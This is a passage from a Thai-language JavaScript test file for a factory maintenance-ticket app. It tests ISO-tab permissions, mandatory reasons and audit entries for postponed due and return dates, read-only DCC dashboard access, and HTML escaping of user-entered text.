  assert.ok(/NEED_LOGIN = \[[^\]]*"iso"/.test(app) && /iso: \["ติดตาม ISO"/.test(app) && app.includes('if (name === "iso") openIsoTab();'));
  assert.ok(app.includes('$("#navIso")?.classList.toggle("hidden", !(on && ISO.level));'), "applyLock คำนวณเมนูใหม่ทุกครั้งที่ล็อกอิน/ออก");
  assert.ok(/ISO\.data = null; ISO\.level = ""; ISO\.restricted = false;[\s\S]{0,200}rdAccess\(\);\s*isoAccess\(\);/.test(app), "เปลี่ยนคน = ล้างข้อมูลหน้า ISO ของคนก่อนแล้วถามสิทธิ์ใหม่");
  assert.ok(/function loadMe\(\) \{[\s\S]*?rdAccess\(\);[^\n]*\n\s*isoAccess\(\);/.test(app), "กู้ตัวตนจาก sessionStorage แล้วต้องถามสิทธิ์ ISO ด้วย");
  assert.ok(/#tab-iso \.rd-kpis/.test(css) && /#tab-iso \.rd-kpi\[data-tone="late"\]/.test(css), "การ์ดสรุปของหน้า ISO มีสไตล์");
  // ฟอร์มผู้ใช้ของแอดมิน: ต้องมีตัวเลือก DCC และอ่านค่าเดิมกลับมาได้ — ไม่งั้นเปิดแก้คนที่เป็น DCC แล้วกดบันทึก สิทธิ์หายเงียบ ๆ
  const permOf = new Function(app.match(/const admPermOf = [^\n]*\n/)[0] + "; return admPermOf;")();
  assert.deepStrictEqual(["DCC", "dcc", " RD, DCC", "RDVIEW", "RD", "FOO", ""].map((p) => permOf({ perms: p })), ["DCC", "DCC", "DCC", "RDVIEW", "RD", "", ""], "DCC ชนะ RD (server ตัด R&D ของ DCC ทิ้ง ฟอร์มโชว์สิ่งที่มีผลจริง)");
  assert.ok(app.includes('<option value="DCC"${pm === "DCC" ? " selected" : ""}>${ADM_PERM.DCC}</option>'), "ฟอร์มผู้ใช้มีตัวเลือก DCC");

  // รันของจริง: ตัดก้อน ISO ออกจาก app.html
  const src = app.slice(app.indexOf("const ISO = {"), app.indexOf("async function rdAccess() {"));
  const run = (env) => new Function("$", "esc", "tt", "fmtDT", "fmtD", "engNav", "TV_URL", "ME", "gsAuth", "applyLock",
    src + "; return { ISO, isoAccess, openIsoTab, paintIso };")(env.$, (s) => String(s ?? "").replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c])),
    env.tt || ((th) => th), (x) => "DT:" + x, (x) => "D:" + x, env.engNav || (() => {}), !!env.tv, env.me === undefined ? { role: "MT" } : env.me, env.gsAuth, env.applyLock || (() => {}));
  const els = {}, el = (id) => els[id] || (els[id] = { id, innerHTML: "", textContent: "", cls: new Set(), classList: { add(c) { els[id].cls.add(c); }, remove(c) { els[id].cls.delete(c); }, toggle(c, on) { on ? els[id].cls.add(c) : els[id].cls.delete(c); } } });
  const $ = (s) => el(s);

  // สิทธิ์ → เมนู
  let engCalls = 0;
  const calls = [];
  const mk = (reply, me) => run({ $, me, engNav: () => engCalls++, gsAuth: async (name) => { calls.push(name); if (reply instanceof Error) throw reply; return reply; } });
  PENDING.push((async () => {
    let r = mk({ level: "view", restricted: true });
    await r.isoAccess();
    assert.deepStrictEqual([r.ISO.level, r.ISO.restricted, els["#navIso"].cls.has("hidden")], ["view", true, false], "DCC: เมนู ISO ขึ้น และถูกจำกัด");
    assert.ok(engCalls >= 1, "หลังรู้สิทธิ์ต้องคำนวณเมนูงานวิศวกรใหม่ (DCC ต้องหาย)");
    r = mk({ level: "", restricted: false });
    await r.isoAccess();
    assert.strictEqual(els["#navIso"].cls.has("hidden"), true, "คนทั่วไป: ไม่เห็นเมนู ISO");
    r = mk(new Error("เครือข่ายล่ม"));
    await r.isoAccess();
    assert.deepStrictEqual([r.ISO.level, els["#navIso"].cls.has("hidden")], ["", true], "ถามสิทธิ์ไม่ได้ = ไม่โชว์เมนู (ปลอดภัยไว้ก่อน)");
    r = mk({ level: "view" }, null);
    calls.length = 0; await r.isoAccess();
    assert.deepStrictEqual([calls.length, els["#navIso"].cls.has("hidden")], [0, true], "ยังไม่ล็อกอิน: ไม่ยิง api และซ่อมเมนู");
    r = run({ $, tv: true, gsAuth: async () => { throw new Error("ต้องไม่เรียก"); } });
    await r.isoAccess();
    assert.strictEqual(r.ISO.level, "", "โหมดทีวีไม่มีหน้า ISO");

    // เปิดหน้า: ไม่มีสิทธิ์ = ไม่ยิง api
    r = mk({ level: "" });
    calls.length = 0; await r.openIsoTab();
    assert.deepStrictEqual([calls.length, els["#isoMsg"].textContent], [0, "หน้านี้สำหรับ DCC และผู้ดูแลระบบเท่านั้น"]);

    // วาดหน้า: ข้อมูลครบ · ส่วนที่พัง · ข้อความจากผู้ใช้ต้องถูก escape
    const data = {
      asOf: "2026-10-20",
      tickets: { openCount: 5, waitingCount: 2, waiting: [{ id: "T2", machine: "Extrusion <1>", assignee: "สมชาย", since: "2026-10-11", days: 9 }], rejectedCount: 1, rejected: [{ id: "T3", machine: "M", assignee: "", note: "ยังรั่ว", by: "สมหญิง" }],
        overdueCount: 1, overdue: [{ id: "T4", machine: "M", priority: "ด่วน", status: "รอซ่อม", due: "2026-10-15", days: 5 }], cancelledCount: 2, cancelledNoReason: 1, cancelled: [{ id: "T7", machine: "M", reason: "แจ้งซ้ำ", noReason: false }, { id: "T8", machine: "M", reason: "", noReason: true }] },
      pm: { month: "2026-10", overdueCount: 1, overdue: [{ id: "P1", machine: "M", task: "ตรวจ", planned: "2026-10-01", status: "วางแผนไว้", owner: "" }], cancelledCount: 1, cancelledNoReason: 0, cancelled: [{ id: "P5", machine: "M", task: "ตรวจ", planned: "2026-08-01", reason: "ปิดเครื่อง", noReason: false }], summary: { total: 4, done: 3, compliance: 75 } },
      check: { days: [{ date: "2026-10-20", total: 10, checked: 10, abnormal: 1, noWho: false }, { date: "2026-10-19", total: 10, checked: 6, abnormal: 0, noWho: true }] },
      param: { error: "ยังไม่ได้ตั้ง PARAM_SHEET_ID" },
      docs: { repairForm: "FM-MT-04/Rev.02", manualCount: 2, manualNoFile: ["คู่มือไม่มีไฟล์"] },
      audit: [{ at: "2026-10-20T01:00:00.000Z", by: "แอดมิน", action: "แก้ใบ", ref: "T1", field: "สถานะ", oldValue: "<b>รอซ่อม</b>", newValue: "กำลังซ่อม" }]
    };
    r = mk({ level: "view" });
    await r.isoAccess();
    const rr = run({ $, gsAuth: async (n) => (n === "apiIsoOverview" ? data : { level: "view" }) });
    await rr.isoAccess();
    await rr.openIsoTab();
    const html = els["#isoBody"].innerHTML;
    assert.ok(html.includes("T2") && html.includes("Extrusion &lt;1&gt;") && !html.includes("Extrusion <1>"), "ชื่อเครื่องที่มีอักขระพิเศษต้องถูก escape");
    assert.ok(!html.includes("<b>รอซ่อม</b>") && html.includes("&lt;b&gt;รอซ่อม&lt;/b&gt;"), "ค่าเดิมใน Audit ที่ผู้ใช้พิมพ์เองต้องถูก escape");
    assert.ok(html.includes("ไม่มีเหตุผล") && (html.match(/adm-tag-miss/g) || []).length === 2, "ป้ายเหลืองเฉพาะ: ใบที่ยกเลิกโดยไม่มีเหตุผล 1 + วันที่ไม่มีชื่อผู้ตรวจ 1 (ใบที่มีเหตุผลไม่ถูกติดป้าย)");
    assert.ok(html.includes("PARAM_SHEET_ID") && html.includes('role="alert"'), "ส่วนที่พังบอกข้อความของส่วนนั้น");
    assert.ok(html.includes("75%") && html.includes("FM-MT-04/Rev.02") && html.includes("คู่มือไม่มีไฟล์"), "ตัวเลขหลักและเอกสารขึ้นครบ");
    assert.strictEqual((html.match(/class="panel"/g) || []).length, 6, "หกส่วน: ใบแจ้งซ่อม · PM · เช็คชีต · พารามิเตอร์ · เอกสาร · Audit");
    assert.strictEqual((html.match(/class="stat rd-kpi"/g) || []).length, 8, "การ์ดสรุป 8 ใบ");
    assert.ok(/data-tone="late"[^]*?ส่งกลับแก้ไข/.test(html), "มีใบถูกส่งกลับ = การ์ดเป็นสีแดง");
    // ทุกส่วนพังพร้อมกัน ก็ยังวาดได้ ไม่ล้มทั้งหน้า
    const bad = { asOf: "x", tickets: { error: "a" }, pm: { error: "b" }, check: { error: "c" }, param: { error: "d" }, docs: { error: "e" }, audit: { error: "f" } };
    const r3 = run({ $, gsAuth: async (n) => (n === "apiIsoOverview" ? bad : { level: "view" }) });
    await r3.isoAccess(); await r3.openIsoTab();
    assert.ok(["a", "b", "c", "d", "e", "f"].every((m) => els["#isoBody"].innerHTML.includes(">" + m + "<")), "ทุกส่วนพังก็ยังวาดข้อความของแต่ละส่วนได้");
  })());
}

/* ═══ เหตุผลที่เลื่อน/เปลี่ยนกำหนดซ่อมเสร็จ (due_at) — บังคับที่จุดเขียนจุดเดียว ═══ */
{
  const g = {};
  const code = fs.readFileSync("gas/Code.gs", "utf8");
  vm.runInNewContext(code, g);
  const audits = [];
  Object.assign(g, { Logger: { log: () => {} }, cfg_: (k, d) => d, canonTech_: (v) => v, SpreadsheetApp: { flush: () => {} },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) }, writeAudit_: (a, t, d, who) => audits.push({ a, t, d, who }) });
  const head = Object.values(g.FIELD_MAP), at = (k) => head.indexOf(g.FIELD_MAP[k]);
  const DUE = "2026-10-20T08:00:00.000Z";
  const row = head.map(() => "");
  row[at("ticket_id")] = "T1"; row[at("status")] = "รอซ่อม"; row[at("priority")] = "ปกติ"; row[at("created_at")] = new Date("2026-10-15T01:00:00Z"); row[at("due_at")] = new Date(DUE);
  const data = [head, row];
  g.sheet_ = () => ({ getLastColumn: () => head.length, getLastRow: () => data.length,
    getRange: (r, c, n, m) => ({ getValues: () => data.slice(r - 1, r - 1 + n).map((x) => x.slice(c - 1, c - 1 + m)),
      setValues: (v) => v.forEach((vr, i) => vr.forEach((x, j) => { data[r - 1 + i][c - 1 + j] = x; })) }) });
  const dueNow = () => (Object.prototype.toString.call(row[at("due_at")]) === "[object Date]" ? row[at("due_at")].toISOString() : String(row[at("due_at")]));   // Date จาก vm เป็นคนละ realm — instanceof ใช้ไม่ได้
  const upd = (ch, ctx) => g.updateTicketInternal_("T1", ch, Object.assign({ quiet: true, who: "หัวหน้าเอ (LEAD)", needDueReason: true }, ctx));
  const MIN = (n) => new Date(Date.parse(dueNow() || DUE) + n * 60000).toISOString();

  // เลื่อนกำหนดโดยไม่มีเหตุผล → ปฏิเสธ และไม่แตะแถว ไม่ลง Audit
  assert.throws(() => upd({ due_at: MIN(24 * 60) }, { dueReason: "" }), /ต้องระบุเหตุผลที่เลื่อนหรือเปลี่ยนวันกำหนดเสร็จ/);
  assert.strictEqual(dueNow(), DUE, "ปฏิเสธแล้วแถวต้องไม่เปลี่ยน");
  assert.strictEqual(audits.length, 0);

  // มีเหตุผล → เขียน และเหตุผลอยู่ใน Audit คอลัมน์การกระทำ (ไม่ใช่ฟิลด์ของใบ)
  const moved = MIN(24 * 60);
  upd({ due_at: moved }, { dueReason: "รออะไหล่จากต่างประเทศ" });
  assert.strictEqual(dueNow(), moved);
  assert.strictEqual(audits.length, 1);
  assert.strictEqual(audits[0].a, "เลื่อนกำหนดเสร็จ — รออะไหล่จากต่างประเทศ");
  assert.deepStrictEqual(JSON.parse(JSON.stringify(audits[0].d.map((d) => d.field))), ["กำหนดเสร็จ"]);
  assert.strictEqual(audits[0].who, "หัวหน้าเอ (LEAD)");

  // ต่างกันแค่ไม่กี่วินาที (ช่องวันที่ของหน้าเว็บตัดวินาที) = ไม่ใช่การเลื่อน ไม่ต้องมีเหตุผล และไม่ติดป้ายเลื่อน
  audits.length = 0;
  const prev = dueNow();
  upd({ due_at: new Date(Date.parse(prev) + 30000).toISOString() }, {});
  assert.deepStrictEqual([audits.length, audits[0] && audits[0].a], [1, "แก้ไขใบแจ้งซ่อม"], "แก้ระดับวินาที = บันทึกตามปกติ ไม่ใช่การเลื่อนกำหนด");

  // เปลี่ยนสถานะ/ผู้รับผิดชอบโดยไม่แตะกำหนด = ไม่ต้องมีเหตุผล
  audits.length = 0;
  upd({ status: "กำลังซ่อม", assignee: "ช่างชล" }, {});
  assert.strictEqual(audits[0].a, "แก้ไขใบแจ้งซ่อม");

  // ล้างกำหนดทิ้ง = เปลี่ยนกำหนด ต้องมีเหตุผล
  assert.throws(() => upd({ due_at: "" }, {}), /ต้องระบุเหตุผล/);
  upd({ due_at: "" }, { dueReason: "ยกเลิกกำหนด" });
  assert.strictEqual(String(row[at("due_at")]), "");

  // ใบที่ยังไม่เคยมีกำหนด: ตั้งครั้งแรกไม่ต้องมีเหตุผล (ไม่ใช่การเลื่อน)
  audits.length = 0;
  upd({ due_at: "2026-11-01T08:00:00.000Z" }, {});
  assert.deepStrictEqual([audits.length, audits[0].a], [1, "แก้ไขใบแจ้งซ่อม"]);

  // เปลี่ยนระดับความสำคัญโดยไม่ส่งวัน → server คิดกำหนดใหม่ = เปลี่ยนกำหนด ต้องมีเหตุผล
  assert.throws(() => upd({ priority: "วิกฤต" }, {}), /ต้องระบุเหตุผล/);
  assert.strictEqual(row[at("priority")], "ปกติ", "ปฏิเสธแล้วระดับความสำคัญต้องไม่เปลี่ยน");
  audits.length = 0;
  upd({ priority: "วิกฤต" }, { dueReason: "เครื่องหยุดผลิต" });
  assert.ok(/^เลื่อนกำหนดเสร็จ — เครื่องหยุดผลิต$/.test(audits[0].a) && audits[0].d.some((d) => d.field === "กำหนดเสร็จ") && audits[0].d.some((d) => d.field === g.FIELD_MAP.priority));

  // รวมกับลงเวลาย้อนหลัง: ทั้งสองเหตุผลอยู่ใน Audit
  audits.length = 0;
  upd({ due_at: MIN(60) }, { action: "ลงเวลาย้อนหลัง — ลืมกรอก", dueReason: "ขยายเวลา" });
  assert.strictEqual(audits[0].a, "ลงเวลาย้อนหลัง — ลืมกรอก · เลื่อนกำหนดเสร็จ — ขยายเวลา");

  // เส้นทางที่ไม่เปิดตัวบังคับ (ตรวจรับ/สาเหตุ ฯลฯ) ไม่ถูกกระทบ
  audits.length = 0;
  g.updateTicketInternal_("T1", { due_at: MIN(5 * 24 * 60) }, { quiet: true, who: "ระบบ" });
  assert.strictEqual(audits.length, 1);

  // ชั้น apiUpdateTicket: เหตุผลยาวเกินปฏิเสธ · ไม่หลุดเป็นฟิลด์ · ส่งลง ctx
  let ctxSeen = null, chSeen = null;
  g.requireAuth_ = () => ({ name: "หัวหน้าเอ", role: "LEAD" });
  g.updateTicketInternal_ = (id, ch, ctx) => { ctxSeen = ctx; chSeen = ch; return { ok: true }; };
  assert.throws(() => g.apiUpdateTicket("tok", "T1", { due_at: DUE, due_reason: "ก".repeat(201) }), /ยาวเกิน 200/);
  g.apiUpdateTicket("tok", "T1", { due_at: DUE, due_reason: "  ลูกค้าขอเลื่อน\nส่งของ  " });
  assert.deepStrictEqual([ctxSeen.needDueReason, ctxSeen.dueReason], [true, "ลูกค้าขอเลื่อน ส่งของ"], "ตัดช่องว่าง/ขึ้นบรรทัดใหม่ก่อนลง Audit");

  // รายการเลื่อนกำหนดที่หน้า ISO — ดึงเฉพาะแถวที่มีเหตุผล และฟิลด์กำหนดเสร็จ
  const A = (o) => Object.assign({ at: "2026-10-20T01:00:00Z", by: "หัวหน้าเอ (LEAD)", action: "แก้ไขใบแจ้งซ่อม", ref: "T1", field: "สถานะ", oldValue: "", newValue: "" }, o);
  const dc = JSON.parse(JSON.stringify(g.isoDueChanges_([
    A({ action: "เลื่อนกำหนดเสร็จ — รออะไหล่", field: "กำหนดเสร็จ", oldValue: "2026-10-20T08:00:00.000Z", newValue: "2026-10-25T08:00:00.000Z" }),
    A({ action: "เลื่อนกำหนดเสร็จ — รออะไหล่", field: "ผู้รับผิดชอบ" }),          // แถวอื่นของการบันทึกเดียวกัน ไม่ใช่การเลื่อน
    A({ action: "แก้ไขใบแจ้งซ่อม", field: "กำหนดเสร็จ" }),                      // แก้กำหนดแบบไม่มีเหตุผล (ก่อนมีฟีเจอร์) ไม่ปนเข้ารายการ
    A({ action: "ลงเวลาย้อนหลัง — ลืมกรอก · เลื่อนกำหนดเสร็จ — ขยายเวลา", field: "กำหนดเสร็จ", ref: "T2" }),
  ])));
  assert.deepStrictEqual([dc.count, dc.items.map((x) => [x.ref, x.reason])], [2, [["T1", "รออะไหล่"], ["T2", "ขยายเวลา"]]]);
  const bigRows = Array.from({ length: 45 }, (_, i) => A({ action: "เลื่อนกำหนดเสร็จ — r" + i, field: "กำหนดเสร็จ", ref: "T" + i }));
  const big = JSON.parse(JSON.stringify(g.isoDueChanges_(bigRows)));
  assert.deepStrictEqual([big.count, big.items.length], [45, 30], "รายการตัดที่ 30 แต่จำนวนต้องเป็นของจริง");
}

/* ═══ DCC ดู Dashboard · KPI · ภาระงานช่างได้ (หน้าที่ประกาศอ่านอย่างเดียว) แต่ไม่ใช่งานผู้ดูแลระบบ ═══ */
{
  const g = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), g);
  const who = { dcc: { email: "d@x", name: "ดีซีซี", role: "MT", perms: "DCC" }, tech: { email: "t@x", name: "ช่าง", role: "MT", perms: "" } };
  const live = {};
  Object.values(who).forEach((u) => (live[u.email] = { name: u.name, role: u.role, active: true, perms: u.perms }));
  g.userFromToken_ = (t) => (who[t] ? { email: who[t].email, name: who[t].name, role: who[t].role } : null);
  g.usersNow_ = () => live;
  assert.strictEqual(g.requireAuth_("dcc", "LEAD", true).name, "ดีซีซี", "DCC ดูหน้าที่หัวหน้างานดูได้ (อ่านอย่างเดียว)");
  assert.throws(() => g.requireAuth_("dcc", "ADMIN", true), /ไม่มีสิทธิ์/, "งานผู้ดูแลระบบไม่เปิดให้ DCC");
  assert.throws(() => g.requireAuth_("dcc", "LEAD"), /DCC ดูข้อมูลได้อย่างเดียว/, "ไม่ประกาศอ่านอย่างเดียว = เขียนไม่ได้เหมือนเดิม");
  assert.throws(() => g.requireAuth_("tech", "LEAD", true), /ไม่มีสิทธิ์/, "ช่างทั่วไปไม่ได้สิทธิ์เพิ่มจากธง readOnlyOk");
  // ฟังก์ชันที่ Dashboard/KPI ใช้ ต้องเป็นแบบอ่านอย่างเดียวจริง (ไม่งั้น DCC เปิดแล้ว error)
  const code = fs.readFileSync("gas/Code.gs", "utf8");
  ["apiMachineUptime", "apiCheckScore"].forEach((n) => assert.ok(new RegExp("function " + n + "\\(token[^)]*\\) \\{\\s*requireAuth_\\(token, 'LEAD', true\\)").test(code), n + " ต้องประกาศอ่านอย่างเดียว"));
}

/* ═══ เหตุผลเลื่อนกำหนดเสร็จ + DCC ดู Dashboard: ฝั่งหน้าเว็บ (รัน savePlan/applyBulk จริงด้วยของปลอม) ═══ */
{
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8");
  assert.ok(idx.includes('id="bulkDueWhy"') && app.includes('id="mDueWhy"'), "มีช่องเหตุผลทั้งแผงใบเดี่ยวและแถบแก้หลายใบ");
  assert.ok(/\$\("#exportBtn"\)\.classList\.toggle\("hidden", !lead \|\| ISO\.restricted\)/.test(app), "DCC ดู Dashboard ได้แต่ไม่มีปุ่มส่งออก");
  assert.ok(/engNav\(\);\s*applyLock\(\);/.test(app), "รู้ว่าเป็น DCC แล้วต้องคำนวณการล็อกหน้าใหม่ (Dashboard/KPI/ภาระงานเปิดให้เห็น)");

  const fn = (name) => { const i = app.indexOf("function " + name + "("), j = app.indexOf("\n}\n", i); return app.slice(i, j + 3); };
  const elems = {};
  const E = (id, v) => (elems[id] = { value: v || "", focused: false, focus() { this.focused = true; } });
  const toasts = [], updates = [];
  const mk = (t) => new Function("$", "$$", "tickets", "PRIORITY_DEFAULT", "warnUnsavedParts", "updateTicket", "toast", "tt", fn("savePlan") + "; return savePlan;")(
    (s) => elems[s] || null, (s) => (s === "#mAssign .chip.active" ? [{ dataset: { assign: "ช่างชล" } }] : []), [t], "ปกติ", () => false,
    (id, ch, msg) => updates.push({ id, ch, msg }), (m, ok) => toasts.push([m, ok]), (th) => th);
  const T = { ticket_id: "T1", priority: "ปกติ", due_at: "2026-10-20T08:00:00.000Z", pr_no: "" };
  const setup = (o) => { E("#mPri", o.pri || "ปกติ"); E("#mDue", o.due === undefined ? "" : o.due); E("#mPr", ""); E("#mDueWhy", o.why || ""); toasts.length = 0; updates.length = 0; };
  const iso = (d) => new Date(d).toISOString();

  // ย้ายวัน ไม่มีเหตุผล → ไม่ยิง api โฟกัสช่องเหตุผล
  setup({ due: "2026-10-25T15:00" });
  mk(T)("T1");
  assert.deepStrictEqual([updates.length, toasts.length, elems["#mDueWhy"].focused], [0, 1, true]);
  // ย้ายวัน มีเหตุผล → ส่งไปกับ changes
  setup({ due: "2026-10-25T15:00", why: "  รออะไหล่  " });
  mk(T)("T1");
  assert.deepStrictEqual([updates.length, updates[0].ch.due_reason, updates[0].ch.due_at], [1, "รออะไหล่", iso("2026-10-25T15:00")]);
  // ไม่ได้แตะกำหนด (ค่าเดิมในช่อง ต่างแค่วินาที) → ไม่ต้องมีเหตุผล
  const same = new Date(Date.parse(T.due_at) + 20000);
  const pad = (n) => String(n).padStart(2, "0");
  const local = `${same.getFullYear()}-${pad(same.getMonth() + 1)}-${pad(same.getDate())}T${pad(same.getHours())}:${pad(same.getMinutes())}`;
  setup({ due: local });
  mk(T)("T1");
  assert.deepStrictEqual([updates.length, toasts.length], [1, 0], "กำหนดเดิมที่ตัดวินาที ไม่ใช่การเลื่อน");
  // เปลี่ยนความสำคัญแล้วล้างวัน = server คิดกำหนดใหม่ → ต้องมีเหตุผล
  setup({ pri: "วิกฤต", due: "" });
  mk(T)("T1");
  assert.deepStrictEqual([updates.length, toasts.length], [0, 1], "เปลี่ยนระดับแล้วให้ server คิดวันใหม่ = เปลี่ยนกำหนด ต้องมีเหตุผล");
  // ใบที่ยังไม่เคยมีกำหนด ตั้งครั้งแรกไม่ต้องมีเหตุผล
  setup({ due: "2026-10-25T15:00" });
  mk(Object.assign({}, T, { due_at: "" }))("T1");
  assert.deepStrictEqual([updates.length, toasts.length], [1, 0]);
  // ไม่เปลี่ยนอะไรเลย (ระดับเดิม วันเดิมว่าง) → ไม่ต้องมีเหตุผล
  setup({ due: "" });
  mk(T)("T1");
  assert.deepStrictEqual([updates.length, toasts.length], [1, 0]);

  // แก้หลายใบ: เปลี่ยนความสำคัญต้องมีเหตุผล · เปลี่ยนอย่างอื่นไม่ต้อง
  const calls = [];
  const bulkSel = new Set(["A1", "A2"]);
  const mb = () => new Function("$", "$$", "bulkSel", "toast", "tt", "gsAuth", "refresh", "paintBulk",
    "async " + fn("applyBulk") + "; return applyBulk;")(
    (s) => elems[s] || null, () => [], bulkSel, (m, ok) => toasts.push([m, ok]), (th) => th, async (n, ids, ch) => { calls.push({ n, ids, ch }); return { done: ids.length, failed: [] }; }, async () => {}, () => {});
  const bs = (st, as, pr, why) => { E("#bulkStatus", st); E("#bulkAssign", as); E("#bulkPri", pr); E("#bulkDueWhy", why); E("#bulkApply"); toasts.length = 0; calls.length = 0; };
  PENDING.push((async () => {
    bs("", "", "ด่วน", ""); await mb()();
    assert.deepStrictEqual([calls.length, elems["#bulkDueWhy"].focused], [0, true], "เปลี่ยนความสำคัญไม่มีเหตุผล = ไม่ยิง api");
    bs("", "", "ด่วน", " ลูกค้าขอเร่ง "); await mb()();
    assert.deepStrictEqual([calls.length, calls[0].ch.priority, calls[0].ch.due_reason], [1, "ด่วน", "ลูกค้าขอเร่ง"]);
    bs("", "ช่างชล", "", ""); await mb()();
    assert.deepStrictEqual([calls.length, "due_reason" in calls[0].ch], [1, false], "มอบหมายอย่างเดียวไม่ต้องมีเหตุผล และไม่ส่งช่องเหตุผลไป");
  })());

  // หน้า ISO: ตารางเลื่อนกำหนดขึ้น + escape + ส่วนที่พังไม่ล้มทั้งหน้า
  const src = app.slice(app.indexOf("const ISO = {"), app.indexOf("async function rdAccess() {"));
  const out = { html: "" };
  const paint = (data) => new Function("$", "esc", "tt", "fmtDT", "fmtD", "engNav", "TV_URL", "ME", "gsAuth", "applyLock", src + "; ISO.data = " + JSON.stringify(data) + "; paintIso();")(
    () => ({ set innerHTML(v) { out.html = v; }, classList: { add() {}, toggle() {} }, textContent: "" }),
    (s) => String(s ?? "").replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c])), (th) => th, (x) => "DT:" + x, (x) => "D:" + x, () => {}, false, {}, async () => ({}), () => {});
  const none = { tickets: { error: "x" }, pm: { error: "x" }, check: { error: "x" }, param: { error: "x" }, docs: { error: "x" }, audit: [] };
  paint(Object.assign({ asOf: "2026-10-20" }, none, { dueChanges: { count: 1, items: [{ at: "2026-10-20T01:00:00Z", by: "หัวหน้า <b>", ref: "T1", reason: "รอ <i>อะไหล่</i>", oldValue: "2026-10-20T08:00:00.000Z", newValue: "" }] } }));
  assert.ok(out.html.includes("เลื่อนกำหนด (ล่าสุด)") && out.html.includes("กำหนดเสร็จ") && out.html.includes("รอ &lt;i&gt;อะไหล่&lt;/i&gt;") && !out.html.includes("<i>อะไหล่"), "ตารางเลื่อนกำหนดขึ้นและ escape เหตุผลที่ผู้ใช้พิมพ์");
  paint(Object.assign({ asOf: "2026-10-20" }, none, { dueChanges: { error: "อ่าน Audit ไม่ได้" } }));
  assert.ok(out.html.includes("อ่าน Audit ไม่ได้"), "ส่วนนี้พัง ขึ้นข้อความของส่วนนั้น");
  paint(Object.assign({ asOf: "2026-10-20" }, none));   // server เก่าไม่ส่ง dueChanges ก็ยังวาดได้
  assert.ok(out.html.includes("rd-kpis"));
}

/* ═══ เหตุผลเลื่อนกำหนดรับคืน (expect_back) + ประวัติการเลื่อนกำหนดในใบ ═══ */
{
  const g = {};
  const code = fs.readFileSync("gas/Code.gs", "utf8");
  vm.runInNewContext(code, g);
  const audits = [];
  Object.assign(g, { Logger: { log: () => {} }, cfg_: (k, d) => d, canonTech_: (v) => v, SpreadsheetApp: { flush: () => {} },
    dayKey_: (d) => d.toISOString().slice(0, 10),
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) }, writeAudit_: (a, t, d, who) => audits.push({ a, t, d, who }) });
  const head = Object.values(g.FIELD_MAP), at = (k) => head.indexOf(g.FIELD_MAP[k]);
  const row = head.map(() => "");
  row[at("ticket_id")] = "T1"; row[at("status")] = "ส่งซ่อมภายนอก"; row[at("priority")] = "ปกติ"; row[at("created_at")] = new Date("2026-10-15T01:00:00Z");
  row[at("due_at")] = new Date("2026-10-30T08:00:00Z"); row[at("expect_back")] = new Date("2026-10-25T00:00:00Z");
  const data = [head, row];
  g.sheet_ = () => ({ getLastColumn: () => head.length, getLastRow: () => data.length,
    getRange: (r, c, n, m) => ({ getValues: () => data.slice(r - 1, r - 1 + n).map((x) => x.slice(c - 1, c - 1 + m)),
      setValues: (v) => v.forEach((vr, i) => vr.forEach((x, j) => { data[r - 1 + i][c - 1 + j] = x; })) }) });
  const back = () => (Object.prototype.toString.call(row[at("expect_back")]) === "[object Date]" ? row[at("expect_back")].toISOString().slice(0, 10) : String(row[at("expect_back")]));
  const upd = (ch, ctx) => g.updateTicketInternal_("T1", ch, Object.assign({ quiet: true, who: "ช่างชล (TECH)", needDueReason: true }, ctx));

  // เลื่อนวันรับคืนไม่มีเหตุผล → ปฏิเสธ แถวไม่เปลี่ยน
  assert.throws(() => upd({ expect_back: "2026-10-28" }, {}), /ต้องระบุเหตุผลที่เลื่อนหรือเปลี่ยนวันกำหนดรับคืน/);
  assert.strictEqual(back(), "2026-10-25");
  assert.strictEqual(audits.length, 0);
  // มีเหตุผล → เขียน + Audit
  upd({ expect_back: "2026-10-28" }, { backReason: "ผู้รับซ่อมเลื่อนส่งมอบ" });
  assert.strictEqual(back(), "2026-10-28");
  assert.strictEqual(audits[0].a, "เลื่อนกำหนดรับคืน — ผู้รับซ่อมเลื่อนส่งมอบ");
  assert.deepStrictEqual(JSON.parse(JSON.stringify(audits[0].d.map((d) => d.field))), ["กำหนดรับคืน"]);
  // วันเดียวกัน (เวลาต่างกัน) = ไม่ใช่การเลื่อน
  audits.length = 0;
  upd({ expect_back: "2026-10-28T05:00:00Z" }, {});
  assert.ok(audits.length === 0 || audits[0].a === "แก้ไขใบแจ้งซ่อม", "วันเดิมเวลาต่าง ไม่ติดป้ายเลื่อน");
  // ล้างวันรับคืนทิ้งต้องมีเหตุผล · ตั้งครั้งแรกไม่ต้อง
  assert.throws(() => upd({ expect_back: "" }, {}), /ต้องระบุเหตุผล/);
  upd({ expect_back: "" }, { backReason: "ได้ของคืนแล้ว" });
  audits.length = 0;
  upd({ expect_back: "2026-11-05" }, {});
  assert.strictEqual(audits[0].a, "แก้ไขใบแจ้งซ่อม", "ตั้งกำหนดรับคืนครั้งแรกไม่ต้องมีเหตุผล");
  // เปลี่ยนสองกำหนดพร้อมกัน: ต้องมีเหตุผลทั้งคู่ และ Audit บันทึกทั้งสอง
  assert.throws(() => upd({ expect_back: "2026-11-09", due_at: "2026-11-20T08:00:00Z" }, { backReason: "ก" }), /กำหนดเสร็จ/, "ขาดเหตุผลของกำหนดเสร็จ");
  audits.length = 0;
  upd({ expect_back: "2026-11-09", due_at: "2026-11-20T08:00:00Z" }, { backReason: "รอของ · ลูกค้า", dueReason: "ขยายเวลา" });
  assert.strictEqual(audits[0].a, "เลื่อนกำหนดเสร็จ — ขยายเวลา · เลื่อนกำหนดรับคืน — รอของ · ลูกค้า");
  // ไม่เปิดตัวบังคับ (เส้นทางภายใน) ไม่ถูกกระทบ
  audits.length = 0;
  g.updateTicketInternal_("T1", { expect_back: "2026-12-01" }, { quiet: true, who: "ระบบ" });
  assert.strictEqual(audits.length, 1);

  // แยกเหตุผลของแต่ละกำหนดจากแถว Audit (เหตุผลมี " · " ปนได้) + ติดป้ายชนิด
